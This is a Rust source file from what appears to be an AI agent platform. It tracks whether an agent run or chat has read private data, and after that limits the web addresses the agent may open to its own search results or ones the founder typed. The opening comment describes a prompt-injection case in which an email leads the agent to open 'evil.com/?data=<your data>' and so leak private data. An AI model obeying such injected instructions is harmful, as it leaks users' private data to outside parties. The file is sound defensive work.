//! Who is calling, and what the run has already read. All of it comes from the database, never from the request.
//!
//! A run that read an email could be tricked by it into opening `evil.com/?data=<your data>`. That leaks without
//! sending anything. So once a run has read private data, it may only open addresses it can't have made up itself.

use sqlx::types::Json;
use uuid::Uuid;

use crate::db::Tx;
use crate::error::Error;
use crate::routes::Call;
use crate::rules::{Agent, same_address, typed};
use crate::tools::Tool;
use crate::web::Page;

pub struct Caller {
    pub run_id: Uuid,
    pub agent_id: Uuid,
    /// The version of the agent this run started with. Only runs from before versions existed have none.
    pub version: Option<i32>,
    pub card_id: Option<Uuid>,
    session_id: Option<Uuid>,
    /// This run, or an earlier one in the same chat, has read private data.
    pub read_private: bool,
    pub agent: Agent,
}

pub async fn find(tx: &mut Tx, call: &Call, tool: Option<&Tool>) -> Result<Caller, Error> {
    let app = tool.and_then(|t| t.app.clone()).unwrap_or_default();
    sqlx::query!(
        "SELECT r.agent_id, r.agent_version, r.card_id, r.session_id, a.role, p.tools AS \"tools?\",
                a.revoked_at IS NOT NULL AS \"revoked!\",
                (r.read_private_at IS NOT NULL OR s.read_private_at IS NOT NULL) AS \"read_private!\",
                (r.status <> 'queued' AND r.ended_at IS NULL AND r.stop_requested_at IS NULL) AS \"working!\",
                EXISTS (SELECT FROM run_steps t WHERE t.tenant_id = r.tenant_id AND t.run_id = r.id AND t.turn = $3
                           AND t.place = $4 AND t.kind = CASE WHEN $4 = 0 THEN 'progress' ELSE 'tool' END AND t.ended_at IS NULL) AS \"step!\"
           FROM runs r JOIN agents a ON a.tenant_id = r.tenant_id AND a.id = r.agent_id
           LEFT JOIN sessions s ON s.tenant_id = r.tenant_id AND s.id = r.session_id
           LEFT JOIN agent_permissions p ON p.tenant_id = a.tenant_id AND p.agent_id = a.id AND p.app = $2
          WHERE r.id = $1",
        call.run_id,
        app,
        call.turn,
        call.place
    )
    .fetch_optional(&mut **tx)
    .await?
    .map(|row| Caller {
        run_id: call.run_id,
        agent_id: row.agent_id,
        version: row.agent_version,
        card_id: row.card_id,
        session_id: row.session_id,
        read_private: row.read_private,
        agent: Agent { revoked: row.revoked, working: row.working && row.step, role: row.role, tools: row.tools },
    })
    .ok_or_else(|| Error::Refused("this company has no such run".into()))
}

/// On the chat too: the next message starts a new run, and that one still knows what this one read.
pub async fn mark_private(tx: &mut Tx, caller: &Caller) -> Result<(), Error> {
    sqlx::query!("UPDATE runs SET read_private_at = now() WHERE id = $1 AND read_private_at IS NULL", caller.run_id)
        .execute(&mut **tx)
        .await?;
    sqlx::query!("UPDATE sessions SET read_private_at = now() WHERE id = $1 AND read_private_at IS NULL", caller.session_id)
        .execute(&mut **tx)
        .await?;
    Ok(())
}

/// After reading private data: only an address from a search of this run or chat, or one the founder typed in this chat.
pub async fn check_address(tx: &mut Tx, caller: &Caller, url: &str) -> Result<(), Error> {
    let searches = sqlx::query_scalar!(
        "SELECT w.pages AS \"pages: Json<Vec<Page>>\" FROM web_calls w
          WHERE w.status = 'succeeded' AND w.tool LIKE 'search\\_%'
            AND w.run_id IN (SELECT r.id FROM runs r WHERE r.id = $1 OR r.session_id = $2)",
        caller.run_id,
        caller.session_id
    )
    .fetch_all(&mut **tx)
    .await?;
    if searches.iter().flat_map(|Json(pages)| pages).any(|page| same_address(&page.url, url)) {
        return Ok(());
    }
    // from_user_id: the worker can't write that, so an agent can't pretend that a person typed it
    let messages = sqlx::query_scalar!(
        "SELECT text FROM messages WHERE session_id = $1 AND from_user_id IS NOT NULL",
        caller.session_id
    )
    .fetch_all(&mut **tx)
    .await?;
    if messages.iter().any(|text| typed(text, url)) {
        return Ok(());
    }
    Err(Error::Refused(
        "this chat has read private data, so it can only open pages from its search results or addresses the founder typed".into(),
    ))
}
